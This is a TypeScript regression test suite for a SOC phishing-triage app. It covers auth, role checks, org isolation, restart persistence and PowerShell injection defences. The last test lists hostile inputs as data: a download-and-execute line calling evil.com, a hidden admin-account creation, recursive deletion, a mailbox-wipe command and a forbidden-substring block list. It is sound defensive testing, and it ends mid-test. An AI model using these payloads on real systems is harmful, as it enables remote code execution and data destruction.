import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import http from 'node:http';
import { after, afterEach, beforeEach, describe, it } from 'node:test';
import { eq } from 'drizzle-orm';
import { createApiApp } from '../server.ts';
import {
  bootstrapFirstAdminWithFirebase,
  cleanupTestOrganizations,
  ensureOrganization,
  filterReportForRole,
  saveSocCase,
  syncAuthenticatedFirebaseUser,
} from '../server/authStore.ts';
import { deleteApp, getApps } from 'firebase-admin/app';
import {
  getFirebaseAdminApp,
  getFirebaseAdminConfigStatus,
  normalizeAndValidatePrivateKey,
  resetFirebaseAdminCacheForTesting,
  resolveFirebaseAdminConfig,
  TokenVerificationError,
  type VerifiedFirebaseToken,
} from '../server/firebaseAdmin.ts';
import { getQuotaSnapshot, recordGeminiUsage } from '../server/quotaStore.ts';
import {
  assertSafePowerShellTemplate,
  attachDeterministicRemediationTemplates,
  buildDeterministicRemediationTemplates,
  validateStrictDomain,
  validateStrictEmail,
  validateStrictSubject,
} from '../server/remediationTemplates.ts';
import { getDb, resetPoolForRestartTest } from '../src/db/index.ts';
import { quotaEvents } from '../src/db/schema.ts';
import {
  DEFAULT_ORGANIZATION_CONTEXT,
  SAMPLE_EMAIL_PRESETS,
} from '../src/data/sampleEmails.ts';
import {
  buildRuleBasedFallbackReport,
  runLocalPreExtraction,
} from '../src/utils/localForensics.ts';

type TokenFixture =
  | { kind: 'valid'; claims: VerifiedFirebaseToken }
  | { kind: 'expired' }
  | { kind: 'revoked' };

const tokenFixtures = new Map<string, TokenFixture>();
const createdTestOrgIds = new Set<string>();
const createdTestUids = new Set<string>();

function newTestOrgId(label: string): string {
  const id = `org-test-${label}-${crypto.randomUUID().slice(0, 8)}`;
  createdTestOrgIds.add(id);
  return id;
}

function newTestUid(label: string): string {
  const uid = `uid-test-${label}-${crypto.randomUUID().slice(0, 8)}`;
  createdTestUids.add(uid);
  return uid;
}

function makeValidToken(
  tokenString: string,
  overrides: Partial<VerifiedFirebaseToken> & { uid: string; email: string }
): string {
  const nowSec = Math.floor(Date.now() / 1000);
  createdTestUids.add(overrides.uid);
  tokenFixtures.set(tokenString, {
    kind: 'valid',
    claims: {
      uid: overrides.uid,
      email: overrides.email.toLowerCase(),
      emailVerified: overrides.emailVerified ?? true,
      name: overrides.name ?? overrides.email.split('@')[0],
      authTime: overrides.authTime ?? nowSec,
      iat: overrides.iat ?? nowSec,
      exp: overrides.exp ?? nowSec + 3600,
      signInProvider: overrides.signInProvider ?? 'password',
    },
  });
  return tokenString;
}

async function mockVerifyToken(idToken: string): Promise<VerifiedFirebaseToken> {
  const fixture = tokenFixtures.get(idToken);
  if (!fixture) {
    throw new TokenVerificationError('INVALID', 'Invalid Firebase ID token.');
  }
  if (fixture.kind === 'expired') {
    throw new TokenVerificationError('EXPIRED', 'Firebase session token has expired.');
  }
  if (fixture.kind === 'revoked') {
    throw new TokenVerificationError('REVOKED', 'Firebase session has been revoked.');
  }
  return fixture.claims;
}

async function startTestServer(defaultOrgId: string): Promise<{
  server: http.Server;
  baseUrl: string;
  close: () => Promise<void>;
}> {
  const app = createApiApp({ verifyToken: mockVerifyToken, defaultOrgId });
  const server = http.createServer(app);
  await new Promise<void>((resolve) => {
    server.listen(0, '127.0.0.1', () => resolve());
  });
  const addr = server.address();
  if (!addr || typeof addr === 'string') {
    throw new Error('Failed to bind ephemeral test port');
  }
  return {
    server,
    baseUrl: `http://127.0.0.1:${addr.port}`,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

async function apiRequest(
  baseUrl: string,
  method: string,
  route: string,
  options?: { token?: string; body?: unknown }
): Promise<{ status: number; json: Record<string, unknown> }> {
  const headers: Record<string, string> = {};
  if (options?.token) {
    headers.Authorization = `Bearer ${options.token}`;
  }
  if (options?.body !== undefined) {
    headers['Content-Type'] = 'application/json';
  }
  const res = await fetch(`${baseUrl}${route}`, {
    method,
    headers,
    body: options?.body !== undefined ? JSON.stringify(options.body) : undefined,
  });
  const json = (await res.json().catch(() => ({}))) as Record<string, unknown>;
  return { status: res.status, json };
}

describe('SOC Copilot Security, PostgreSQL Persistence & PowerShell Injection Regression Suite', () => {
  let activeHandle: { close: () => Promise<void>; baseUrl: string } | null = null;
  let currentOrgId = '';

  beforeEach(async () => {
    tokenFixtures.clear();
    currentOrgId = newTestOrgId('suite');
    activeHandle = await startTestServer(currentOrgId);
  });

  afterEach(async () => {
    if (activeHandle) {
      await activeHandle.close();
      activeHandle = null;
    }
  });

  after(async () => {
    await cleanupTestOrganizations(
      Array.from(createdTestOrgIds),
      Array.from(createdTestUids)
    );
    await resetPoolForRestartTest();
  });

  it('rejects unauthenticated and forged-token requests on all protected endpoints', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const protectedEndpoints: Array<[string, string]> = [
      ['GET', '/api/auth/me'],
      ['GET', '/api/quota'],
      ['GET', '/api/org-context'],
      ['PUT', '/api/org-context'],
      ['GET', '/api/cases'],
      ['GET', '/api/admin/users'],
      ['GET', '/api/admin/audit-log'],
      ['POST', '/api/triage'],
    ];

    for (const [method, route] of protectedEndpoints) {
      const noAuth = await apiRequest(baseUrl, method, route, {
        body: method === 'POST' || method === 'PUT' ? {} : undefined,
      });
      assert.equal(noAuth.status, 401, `${method} ${route} should reject missing token with 401`);

      const badToken = await apiRequest(baseUrl, method, route, {
        token: 'forged.jwt.token',
        body: method === 'POST' || method === 'PUT' ? {} : undefined,
      });
      assert.equal(badToken.status, 401, `${method} ${route} should reject invalid token with 401`);
    }
  });

  it('enforces one-time first-run admin bootstrap, email verification, and blocks self-escalation', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const unverifiedToken = makeValidToken('tok.unverified.admin', {
      uid: newTestUid('unverified'),
      email: 'unverified@acmecorp.com',
      emailVerified: false,
    });
    const unverifiedBootstrap = await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: unverifiedToken,
      body: { fullName: 'Unverified User' },
    });
    assert.equal(unverifiedBootstrap.status, 403);

    // Legitimate first-run admin claim
    const adminToken = makeValidToken('tok.admin.1', {
      uid: newTestUid('admin1'),
      email: 'admin@acmecorp.com',
      emailVerified: true,
    });
    const firstBootstrap = await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: adminToken,
      body: { fullName: 'Elena Vance' },
    });
    assert.equal(firstBootstrap.status, 201);
    assert.equal((firstBootstrap.json.user as { role: string }).role, 'soc_admin');

    // Second user attempting to claim first-run admin is blocked (409)
    const attackerToken = makeValidToken('tok.attacker.1', {
      uid: newTestUid('attacker1'),
      email: 'attacker@acmecorp.com',
      emailVerified: true,
    });
    const secondBootstrap = await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: attackerToken,
      body: { fullName: 'Malicious User' },
    });
    assert.equal(secondBootstrap.status, 409);

    // Self-registration attempting to supply role: "soc_admin" MUST still receive tier1_analyst
    const signupRes = await apiRequest(baseUrl, 'POST', '/api/auth/sync', {
      token: attackerToken,
      body: { fullName: 'Self Escalator', role: 'soc_admin', orgId: 'org-other' },
    });
    assert.equal(signupRes.status, 201);
    const syncedUser = signupRes.json.user as { role: string; orgId: string };
    assert.equal(syncedUser.role, 'tier1_analyst');
    assert.equal(syncedUser.orgId, currentOrgId);
  });

  it('blocks unauthorized role escalation and enforces Tier-1 / Tier-2 / SOC Admin least privilege', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const adminUid = newTestUid('admin-rbac');
    const tier1Uid = newTestUid('tier1-rbac');

    const adminToken = makeValidToken('tok.admin.rbac', {
      uid: adminUid,
      email: 'admin@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: adminToken,
      body: { fullName: 'SOC Admin' },
    });

    const tier1Token = makeValidToken('tok.tier1.rbac', {
      uid: tier1Uid,
      email: 'tier1@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/sync', {
      token: tier1Token,
      body: { fullName: 'Tier1 Analyst' },
    });

    // Tier-1 cannot view admin users, promote themselves, read audit logs, or edit org policy
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/admin/users', { token: tier1Token })).status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${tier1Uid}/role`, {
          token: tier1Token,
          body: { role: 'soc_admin' },
        })
      ).status,
      403
    );
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/admin/audit-log', { token: tier1Token })).status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'PUT', '/api/org-context', {
          token: tier1Token,
          body: { companyDomain: 'evil.com', targetDepartment: 'Finance', vipExecutives: [] },
        })
      ).status,
      403
    );

    // SOC Admin promotes Tier-1 -> Tier-2 Responder
    const promoteRes = await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${tier1Uid}/role`, {
      token: adminToken,
      body: { role: 'tier2_responder' },
    });
    assert.equal(promoteRes.status, 200);
    assert.equal((promoteRes.json.user as { role: string }).role, 'tier2_responder');

    // Tier-2 STILL cannot edit org policy or manage users
    assert.equal(
      (
        await apiRequest(baseUrl, 'PUT', '/api/org-context', {
          token: tier1Token,
          body: { companyDomain: 'evil.com', targetDepartment: 'Finance', vipExecutives: [] },
        })
      ).status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${adminUid}/role`, {
          token: tier1Token,
          body: { role: 'tier1_analyst' },
        })
      ).status,
      403
    );

    // SOC Admin cannot demote the last active admin
    const selfDemote = await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${adminUid}/role`, {
      token: adminToken,
      body: { role: 'tier2_responder' },
    });
    assert.equal(selfDemote.status, 400);

    // Verify audit log recorded both denials and admin promotion
    const auditRes = await apiRequest(baseUrl, 'GET', '/api/admin/audit-log', {
      token: adminToken,
    });
    assert.equal(auditRes.status, 200);
    const entries = auditRes.json.entries as Array<{ action: string; outcome: string }>;
    assert.ok(entries.some((e) => e.action === 'ROLE_UPDATED' && e.outcome === 'ALLOW'));
    assert.ok(entries.some((e) => e.action === 'ACCESS_DENIED' && e.outcome === 'DENY'));
  });

  it('enforces case-level isolation within an org and strict cross-organization isolation', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const adminAUid = newTestUid('orgA-admin');
    const tier1AUid = newTestUid('orgA-t1a');
    const tier1BUid = newTestUid('orgA-t1b');
    const tier2AUid = newTestUid('orgA-t2');
    const orgBId = newTestOrgId('globex');
    const adminBUid = newTestUid('orgB-admin');

    const adminAToken = makeValidToken('tok.orgA.admin', {
      uid: adminAUid,
      email: 'admin@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: adminAToken,
      body: { fullName: 'OrgA Admin' },
    });

    const tier1AToken = makeValidToken('tok.orgA.t1a', {
      uid: tier1AUid,
      email: 'alice@acmecorp.com',
    });
    const tier1ASync = await apiRequest(baseUrl, 'POST', '/api/auth/sync', { token: tier1AToken });
    const tier1AUser = tier1ASync.json.user as Parameters<typeof saveSocCase>[0]['actor'];

    const tier1BToken = makeValidToken('tok.orgA.t1b', {
      uid: tier1BUid,
      email: 'bob@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/sync', { token: tier1BToken });

    const tier2AToken = makeValidToken('tok.orgA.t2', {
      uid: tier2AUid,
      email: 'responder@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/sync', { token: tier2AToken });
    await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${tier2AUid}/role`, {
      token: adminAToken,
      body: { role: 'tier2_responder' },
    });

    // Save a SOC case owned by Tier-1 Alice in Org A with deterministic backend templates attached
    const sample = SAMPLE_EMAIL_PRESETS[0];
    const baseReport = buildRuleBasedFallbackReport({
      headers: sample.headers,
      body: sample.body,
      fileName: sample.fileName,
      orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      quotaExhausted: 'DAILY',
      quotaMessage: 'test',
    });
    const localPre = runLocalPreExtraction(
      sample.headers,
      sample.body,
      DEFAULT_ORGANIZATION_CONTEXT
    );
    const fullReport = {
      ...baseReport,
      remediationPlaybook: attachDeterministicRemediationTemplates({
        steps: baseReport.remediationPlaybook ?? [],
        verdict: baseReport.verdict,
        mitreTechniqueId: baseReport.mitreAttack.techniqueId,
        localPre,
        orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      }),
    };
    const savedCase = await saveSocCase({
      actor: tier1AUser,
      headers: sample.headers,
      body: sample.body,
      fileName: sample.fileName,
      report: fullReport,
    });

    // Alice (owner, Tier-1) can read her own case, with SIEM & containment/simulation templates stripped server-side
    const aliceCase = await apiRequest(baseUrl, 'GET', `/api/cases/${savedCase.id}`, {
      token: tier1AToken,
    });
    assert.equal(aliceCase.status, 200);
    const aliceReport = (aliceCase.json.caseRecord as { report: typeof fullReport }).report;
    assert.ok(aliceReport.siemQueries.splunkSpl.includes('Restricted'));
    assert.equal(
      aliceReport.remediationPlaybook?.some((s) => Boolean(s.commandOrRule || s.simulationCommand)),
      false
    );

    // Bob (another Tier-1 in SAME org) is blocked from reading/noting Alice's case
    assert.equal(
      (await apiRequest(baseUrl, 'GET', `/api/cases/${savedCase.id}`, { token: tier1BToken }))
        .status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'POST', `/api/cases/${savedCase.id}/notes`, {
          token: tier1BToken,
          body: { content: 'Unauthorized note' },
        })
      ).status,
      403
    );

    // Org A Tier-2 Responder CAN read Alice's case (receiving full SIEM queries + safe templates) and add notes
    const t2Case = await apiRequest(baseUrl, 'GET', `/api/cases/${savedCase.id}`, {
      token: tier2AToken,
    });
    assert.equal(t2Case.status, 200);
    const t2Report = (t2Case.json.caseRecord as { report: typeof fullReport }).report;
    assert.ok(!t2Report.siemQueries.splunkSpl.includes('Restricted'));
    assert.equal(
      t2Report.remediationPlaybook?.some((s) => Boolean(s.simulationCommand && s.commandOrRule)),
      true
    );

    const t2Note = await apiRequest(baseUrl, 'POST', `/api/cases/${savedCase.id}/notes`, {
      token: tier2AToken,
      body: { content: 'Confirmed credential harvest; tenant preview initiated.' },
    });
    assert.equal(t2Note.status, 201);

    // Seed separate Organization B (Globex) with its own SOC Admin
    await ensureOrganization(orgBId, 'Globex SOC', {
      companyDomain: 'globex.io',
      targetDepartment: 'Finance',
      vipExecutives: [],
    });
    const adminBToken = makeValidToken('tok.orgB.admin', {
      uid: adminBUid,
      email: 'admin@globex.io',
    });
    await bootstrapFirstAdminWithFirebase({
      token: (tokenFixtures.get(adminBToken) as { kind: 'valid'; claims: VerifiedFirebaseToken })
        .claims,
      fullName: 'Globex Admin',
      orgId: orgBId,
    });

    // Org B Admin MUST NOT see Org A cases, users, or audit logs, and gets 403 on direct ID access
    const orgBCases = await apiRequest(baseUrl, 'GET', '/api/cases', { token: adminBToken });
    assert.equal(orgBCases.status, 200);
    assert.equal((orgBCases.json.cases as unknown[]).length, 0);

    assert.equal(
      (await apiRequest(baseUrl, 'GET', `/api/cases/${savedCase.id}`, { token: adminBToken }))
        .status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'POST', `/api/cases/${savedCase.id}/notes`, {
          token: adminBToken,
          body: { content: 'Cross-org injection' },
        })
      ).status,
      403
    );
    assert.equal(
      (await apiRequest(baseUrl, 'DELETE', `/api/cases/${savedCase.id}`, { token: adminBToken }))
        .status,
      403
    );
    assert.equal(
      (
        await apiRequest(baseUrl, 'PATCH', `/api/admin/users/${tier1AUid}/role`, {
          token: adminBToken,
          body: { role: 'soc_admin' },
        })
      ).status,
      403
    );

    const orgBUsers = await apiRequest(baseUrl, 'GET', '/api/admin/users', { token: adminBToken });
    assert.equal(orgBUsers.status, 200);
    const orgBEmails = (orgBUsers.json.users as Array<{ email: string }>).map((u) => u.email);
    assert.deepEqual(orgBEmails, ['admin@globex.io']);
  });

  it('immediately rejects expired, upstream-revoked, logged-out, and suspended sessions', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const adminUid = newTestUid('admin-sess');
    const analystUid = newTestUid('analyst-logout');
    const suspendedUid = newTestUid('analyst-suspend');

    const adminToken = makeValidToken('tok.admin.sess', {
      uid: adminUid,
      email: 'admin@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
      token: adminToken,
      body: { fullName: 'SOC Admin' },
    });

    // Expired Firebase ID token -> 401 EXPIRED
    tokenFixtures.set('tok.expired.jwt', { kind: 'expired' });
    const expiredRes = await apiRequest(baseUrl, 'GET', '/api/auth/me', {
      token: 'tok.expired.jwt',
    });
    assert.equal(expiredRes.status, 401);
    assert.equal(expiredRes.json.code, 'EXPIRED');

    // Upstream revoked Firebase ID token -> 401 REVOKED
    tokenFixtures.set('tok.revoked.jwt', { kind: 'revoked' });
    const revokedRes = await apiRequest(baseUrl, 'GET', '/api/auth/me', {
      token: 'tok.revoked.jwt',
    });
    assert.equal(revokedRes.status, 401);
    assert.equal(revokedRes.json.code, 'REVOKED');

    // Analyst signs in, then signs out -> replaying the captured token returns 401 immediately
    const analystToken = makeValidToken('tok.analyst.logout', {
      uid: analystUid,
      email: 'analyst@acmecorp.com',
    });
    await apiRequest(baseUrl, 'POST', '/api/auth/sync', { token: analystToken });
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/auth/me', { token: analystToken })).status,
      200
    );

    const logoutRes = await apiRequest(baseUrl, 'POST', '/api/auth/logout', {
      token: analystToken,
    });
    assert.equal(logoutRes.status, 200);

    const replayAfterLogout = await apiRequest(baseUrl, 'GET', '/api/auth/me', {
      token: analystToken,
    });
    assert.equal(replayAfterLogout.status, 401);

    // Suspended user's active token is immediately blocked even before token expiry
    const suspendedToken = makeValidToken('tok.analyst.suspend', {
      uid: suspendedUid,
      email: 'suspended@acmecorp.com',
    });
    await syncAuthenticatedFirebaseUser({
      token: (tokenFixtures.get(suspendedToken) as { kind: 'valid'; claims: VerifiedFirebaseToken })
        .claims,
      orgId: currentOrgId,
    });
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/auth/me', { token: suspendedToken })).status,
      200
    );

    const suspendRes = await apiRequest(
      baseUrl,
      'PATCH',
      `/api/admin/users/${suspendedUid}/status`,
      {
        token: adminToken,
        body: { status: 'suspended' },
      }
    );
    assert.equal(suspendRes.status, 200);

    const afterSuspend = await apiRequest(baseUrl, 'GET', '/api/auth/me', {
      token: suspendedToken,
    });
    assert.equal(afterSuspend.status, 403);
  });

  it('persists admin bootstrap lock, roles, cases, analyst notes, revocations, quota, and audit logs across full server restart', async () => {
    const baseUrlBefore = activeHandle!.baseUrl;
    const adminUid = newTestUid('restart-admin');
    const responderUid = newTestUid('restart-t2');
    const revokedUid = newTestUid('restart-revoked');
    const postRestartAttackerUid = newTestUid('restart-attacker');

    // 1. Bootstrap SOC Admin
    const adminToken = makeValidToken('tok.restart.admin', {
      uid: adminUid,
      email: 'restart-admin@acmecorp.com',
    });
    const bootstrapRes = await apiRequest(baseUrlBefore, 'POST', '/api/auth/bootstrap-admin', {
      token: adminToken,
      body: { fullName: 'Persistent Admin' },
    });
    assert.equal(bootstrapRes.status, 201);

    // 2. Register and promote a Tier-2 Responder
    const responderToken = makeValidToken('tok.restart.t2', {
      uid: responderUid,
      email: 'restart-responder@acmecorp.com',
    });
    const syncT2 = await apiRequest(baseUrlBefore, 'POST', '/api/auth/sync', {
      token: responderToken,
      body: { fullName: 'Persistent Responder' },
    });
    assert.equal(syncT2.status, 201);
    const promoteRes = await apiRequest(
      baseUrlBefore,
      'PATCH',
      `/api/admin/users/${responderUid}/role`,
      {
        token: adminToken,
        body: { role: 'tier2_responder' },
      }
    );
    assert.equal(promoteRes.status, 200);

    // 3. Save a SOC case and attach an analyst note
    const sample = SAMPLE_EMAIL_PRESETS[0];
    const report = buildRuleBasedFallbackReport({
      headers: sample.headers,
      body: sample.body,
      fileName: sample.fileName,
      orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      quotaExhausted: 'DAILY',
      quotaMessage: 'restart persistence test',
    });
    const savedCase = await saveSocCase({
      actor: syncT2.json.user as Parameters<typeof saveSocCase>[0]['actor'],
      headers: sample.headers,
      body: sample.body,
      fileName: sample.fileName,
      report,
    });
    const noteRes = await apiRequest(baseUrlBefore, 'POST', `/api/cases/${savedCase.id}/notes`, {
      token: responderToken,
      body: { content: 'Persistent note verified before restart.' },
    });
    assert.equal(noteRes.status, 201);

    // 4. Register a third user and log them out to persist a token revocation
    const revokedToken = makeValidToken('tok.restart.revoked', {
      uid: revokedUid,
      email: 'restart-revoked@acmecorp.com',
    });
    await apiRequest(baseUrlBefore, 'POST', '/api/auth/sync', { token: revokedToken });
    const logoutRes = await apiRequest(baseUrlBefore, 'POST', '/api/auth/logout', {
      token: revokedToken,
    });
    assert.equal(logoutRes.status, 200);

    // 5. Record a unique sentinel Gemini quota usage event and verify count before restart
    const SENTINEL_TOKENS = 13379;
    const quotaBefore = await getQuotaSnapshot();
    await recordGeminiUsage(SENTINEL_TOKENS);
    const quotaAfterRecord = await getQuotaSnapshot();
    assert.equal(quotaAfterRecord.tpmUsed, quotaBefore.tpmUsed + SENTINEL_TOKENS);

    // 6. FULL SIMULATED SERVER RESTART: close HTTP server AND tear down the PostgreSQL pool
    await activeHandle!.close();
    activeHandle = null;
    await resetPoolForRestartTest();

    // Spin up a brand-new Express app + HTTP server connected to the same PostgreSQL DB
    activeHandle = await startTestServer(currentOrgId);
    const baseUrlAfter = activeHandle.baseUrl;

    try {
      // A. Bootstrap MUST remain permanently locked after restart
      const statusAfter = await apiRequest(baseUrlAfter, 'GET', '/api/auth/status');
      assert.equal(statusAfter.status, 200);
      assert.equal(statusAfter.json.needsAdminBootstrap, false);

      const postRestartAttackerToken = makeValidToken('tok.restart.attacker', {
        uid: postRestartAttackerUid,
        email: 'post-restart@acmecorp.com',
      });
      const hijackAttempt = await apiRequest(baseUrlAfter, 'POST', '/api/auth/bootstrap-admin', {
        token: postRestartAttackerToken,
        body: { fullName: 'Post Restart Attacker' },
      });
      assert.equal(hijackAttempt.status, 409);

      // B. Promoted Tier-2 role persists after restart
      const meAfter = await apiRequest(baseUrlAfter, 'GET', '/api/auth/me', {
        token: responderToken,
      });
      assert.equal(meAfter.status, 200);
      assert.equal((meAfter.json.user as { role: string }).role, 'tier2_responder');

      // C. Saved SOC case and analyst note persist after restart
      const caseAfter = await apiRequest(baseUrlAfter, 'GET', `/api/cases/${savedCase.id}`, {
        token: responderToken,
      });
      assert.equal(caseAfter.status, 200);
      const persistedRecord = caseAfter.json.caseRecord as {
        id: string;
        analystNotes: Array<{ content: string }>;
      };
      assert.equal(persistedRecord.id, savedCase.id);
      assert.equal(persistedRecord.analystNotes.length, 1);
      assert.equal(
        persistedRecord.analystNotes[0].content,
        'Persistent note verified before restart.'
      );

      // D. Logged-out user's revoked token is STILL rejected after restart
      const replayAfterRestart = await apiRequest(baseUrlAfter, 'GET', '/api/auth/me', {
        token: revokedToken,
      });
      assert.equal(replayAfterRestart.status, 401);

      // E. Quota usage persists after restart
      const quotaAfterRestart = await apiRequest(baseUrlAfter, 'GET', '/api/quota', {
        token: adminToken,
      });
      assert.equal(quotaAfterRestart.status, 200);
      assert.equal(
        (quotaAfterRestart.json.quota as { tpmUsed: number }).tpmUsed,
        quotaAfterRecord.tpmUsed
      );

      // F. Audit log persists all actions across restart
      const auditAfter = await apiRequest(baseUrlAfter, 'GET', '/api/admin/audit-log', {
        token: adminToken,
      });
      assert.equal(auditAfter.status, 200);
      const actions = new Set(
        (auditAfter.json.entries as Array<{ action: string }>).map((e) => e.action)
      );
      assert.ok(actions.has('ADMIN_BOOTSTRAP'));
      assert.ok(actions.has('ROLE_UPDATED'));
      assert.ok(actions.has('CASE_NOTE_ADDED'));
      assert.ok(actions.has('USER_LOGOUT'));
    } finally {
      // Clean up ONLY the sentinel quota row created by this test
      const db = getDb();
      await db.delete(quotaEvents).where(eq(quotaEvents.tokens, SENTINEL_TOKENS));
    }
  });

  it('serializes concurrent first-run admin bootstrap attempts atomically in PostgreSQL', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const racerAToken = makeValidToken('tok.race.a', {
      uid: newTestUid('race-a'),
      email: 'racer-a@acmecorp.com',
    });
    const racerBToken = makeValidToken('tok.race.b', {
      uid: newTestUid('race-b'),
      email: 'racer-b@acmecorp.com',
    });

    const [resA, resB] = await Promise.all([
      apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
        token: racerAToken,
        body: { fullName: 'Racer A' },
      }),
      apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
        token: racerBToken,
        body: { fullName: 'Racer B' },
      }),
    ]);

    const statuses = [resA.status, resB.status].sort((a, b) => a - b);
    assert.deepEqual(
      statuses,
      [201, 409],
      `Expected exactly one 201 and one 409 under concurrent bootstrap, got ${JSON.stringify(statuses)}`
    );

    const winnerToken = resA.status === 201 ? racerAToken : racerBToken;
    const usersRes = await apiRequest(baseUrl, 'GET', '/api/admin/users', { token: winnerToken });
    assert.equal(usersRes.status, 200);
    const admins = (usersRes.json.users as Array<{ role: string }>).filter(
      (u) => u.role === 'soc_admin'
    );
    assert.equal(admins.length, 1);
  });

  it('blocks PowerShell command injection in Subject/From headers, strips raw AI shell commands, and generates analyst-reviewed -WhatIf templates', () => {
    // 1. Direct validator unit checks against malicious PowerShell metacharacters
    const maliciousSubjects = [
      "Urgent'); Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/p.ps1'); #",
      'Invoice $(whoami) | Remove-Item -Recurse -Force',
      'Alert `calc.exe` && net user pwned Pass123! /add',
      'Payroll Update\nStart-Process powershell -ArgumentList "-enc AAAA"',
      'Wire "Transfer" ; Get-ADUser -Filter *',
    ];
    for (const subj of maliciousSubjects) {
      const result = validateStrictSubject(subj);
      assert.equal(result.safeSubject, null, `Malicious subject must be rejected: ${subj}`);
      assert.equal(result.hadUnsafeCharacters, true);
    }

    const maliciousEmails = [
      'CEO <x"$(whoami)@evil.com>',
      "<attacker';Remove-Item@evil.com>",
      'bad`tick@evil.com',
      'user;calc@evil.com',
      'space in@evil.com',
    ];
    for (const badEmail of maliciousEmails) {
      assert.equal(
        validateStrictEmail(badEmail),
        null,
        `Malicious email must be rejected: ${badEmail}`
      );
    }

    assert.equal(validateStrictDomain('evil.com;whoami'), null);
    assert.equal(validateStrictDomain('evil$(id).com'), null);
    assert.equal(validateStrictDomain('acmecorp-login.support'), 'acmecorp-login.support');

    // 2. End-to-end malicious email payload through localForensics + deterministic backend template builder
    const maliciousHeaders = [
      'From: "IT Helpdesk" <x"$(whoami)@evil-phish.support>',
      "Reply-To: <a';Invoke-Expression@evil-phish.support>",
      "Subject: Urgent'); Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/p.ps1'); #",
      'Authentication-Results: mx.acmecorp.com; spf=fail; dkim=fail; dmarc=fail',
      'Received: from mail.evil-phish.support (198.51.100.42) by mx.acmecorp.com',
    ].join('\n');
    const maliciousBody =
      'Your password expires today! Verify session at https://acmecorp-login.support/reset immediately.';

    // Verify localForensics.ts NEVER emits raw commandOrRule strings directly
    const localFallback = buildRuleBasedFallbackReport({
      headers: maliciousHeaders,
      body: maliciousBody,
      orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      quotaExhausted: 'DAILY',
      quotaMessage: 'test',
    });
    assert.equal(
      localFallback.remediationPlaybook?.some((s) => Boolean(s.commandOrRule)),
      false,
      'buildRuleBasedFallbackReport must never generate inline shell commands'
    );

    const localPre = runLocalPreExtraction(
      maliciousHeaders,
      maliciousBody,
      DEFAULT_ORGANIZATION_CONTEXT
    );

    // Simulate a hostile/compromised AI response injecting a raw destructive PowerShell command
    const aiInjectedSteps = (localFallback.remediationPlaybook ?? []).map((step) => ({
      ...step,
      commandOrRule: 'Remove-Mailbox -Identity * -Force; Invoke-Expression $(whoami)',
    }));

    const securedSteps = attachDeterministicRemediationTemplates({
      steps: aiInjectedSteps,
      verdict: 'MALICIOUS',
      mitreTechniqueId: 'T1566.002',
      localPre,
      orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      dateStamp: '20261206',
    });

    const containStep = securedSteps.find((s) => s.phase === 'CONTAIN');
    assert.ok(containStep, 'CONTAIN step must exist');
    assert.equal(containStep.requiresAnalystReview, true);
    assert.equal(containStep.supportsWhatIf, true);
    assert.ok(
      containStep.validationNotice?.includes('Subject') &&
        containStep.validationNotice?.includes('From'),
      'Validation notice must warn that malicious Subject and From headers were excluded'
    );

    // Verify ZERO attacker payloads or raw Gemini commands survive in ANY step template
    const forbiddenSubstrings = [
      'Invoke-Expression',
      'DownloadString',
      'Remove-Mailbox',
      'Remove-Item',
      'whoami',
      'calc.exe',
      '$(',
      '`',
      ';',
    ];
    for (const step of securedSteps) {
      for (const cmd of [step.simulationCommand, step.commandOrRule].filter(
        (c): c is string => Boolean(c)
      )) {
        assert.doesNotThrow(() => assertSafePowerShellTemplate(cmd));
        for (const forbidden of forbiddenSubstrings) {
          assert.equal(
            cmd.includes(forbidden),
            false,
            `Generated template must never contain "${forbidden}": ${cmd}`
          );
        }
      }
      if (step.simulationCommand) {
        assert.ok(
          step.simulationCommand.includes('-Preview') || step.simulationCommand.includes('-WhatIf'),
          'Simulation template must use -Preview or -WhatIf'
        );
      }
      if (step.commandOrRule) {
        assert.ok(
          step.commandOrRule.includes('ANALYST REVIEW REQUIRED') &&
            step.commandOrRule.includes('-Confirm:$true'),
          'Live containment template must require analyst review and -Confirm:$true'
        );
      }
    }

    // 3. Verify clean, valid indicators produce properly single-quoted safe templates
    const cleanHeaders = [
      'From: "IT Admin" <alerts@acmecorp-verify.support>',
      'Subject: Password Expiration Notice 2026',
